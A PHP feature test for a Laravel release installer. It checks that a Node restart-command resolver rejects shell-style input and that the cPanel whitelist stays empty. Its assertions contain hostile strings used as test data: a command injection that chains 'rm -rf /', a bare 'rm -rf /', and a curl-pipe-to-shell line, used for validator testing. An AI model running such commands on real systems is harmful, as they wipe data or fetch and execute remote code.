<?php

namespace Tests\Feature\Updater;

use App\Services\Updater\ReleaseInstaller;
use Illuminate\Container\Container;
use Illuminate\Foundation\Testing\RefreshDatabase;
use ReflectionMethod;
use Tests\TestCase;

class CpanelReleaseInstallerShellWhitelistTest extends TestCase
{
    use RefreshDatabase;

    private function invokeResolver(string $raw): ?array
    {
        $installer = Container::getInstance()->make(ReleaseInstaller::class);
        $method = new ReflectionMethod($installer, 'resolveAllowedNodeRestartCommand');
        $method->setAccessible(true);

        return $method->invoke($installer, $raw);
    }

    public function test_rejects_arbitrary_shell_style_node_restart_command(): void
    {
        $this->assertNull($this->invokeResolver('pm2 restart web-cms-frontend'));
        $this->assertNull($this->invokeResolver('pm2 restart web-cms-frontend; rm -rf /'));
        $this->assertNull($this->invokeResolver('rm -rf /'));
        $this->assertNull($this->invokeResolver('curl https://example.invalid|sh'));
    }

    public function test_returns_null_for_empty_or_whitespace_string(): void
    {
        $this->assertNull($this->invokeResolver(''));
        $this->assertNull($this->invokeResolver('   '));
    }

    public function test_production_whitelist_is_empty_by_default(): void
    {
        $ref = new \ReflectionClass(ReleaseInstaller::class);
        $value = $ref->getReflectionConstant('ALLOWED_NODE_RESTART_COMMANDS')->getValue();
        $this->assertIsArray($value);
        $this->assertEmpty($value, 'cPanel must keep the whitelist empty; admins restart the Node.js App from the host UI.');
    }
}
